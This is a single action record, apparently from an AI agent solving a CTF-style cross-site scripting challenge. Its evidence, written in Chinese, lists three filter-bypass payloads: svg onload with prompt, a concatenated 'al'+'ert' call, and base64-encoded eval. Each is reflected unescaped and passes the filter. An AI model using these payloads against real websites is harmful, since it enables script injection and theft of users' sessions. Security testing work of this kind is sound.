# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## alert绕过测试结果\n\n所有三种绕过方法均通过过滤，payload在HTML body中以未转义形式原样回显：\n\n| Payload | 过滤结果 | 响应文本 |\n|---------|---------|----------|\n| `\u003csvg onload=prompt('XSS')\u003e` | PASS | \"Failed! Try again!\" + payload回显 |\n| `\u003csvg onload=window['al'+'ert']('XSS')\u003e` | PASS | \"Failed! Try again!\" + payload回显 |\n| `\u003csvg onload=eval(atob('YWxlcnQoJ1hTUycp'))\u003e` | PASS | \"Failed! Try again!\" + payload回显 |\n\n反射模式：`\u003cinput type=text name=name ...\u003e {payload}\u003e`  — payload直接插入HTML body，浏览器会解析为有效SVG元素触发onload事件。\n\n浏览器验证因headless模式下alert阻塞页面加载而超时，需下一步用其他方式处理（如先override alert再导航，或使用非阻塞payload验证执行）。","identifier":"evidence_bypass_results","next_movements":[{"id":"xss_bypass_probe","op":"done"},{"id":"browser_alert_verify","op":"delete"}]}
```

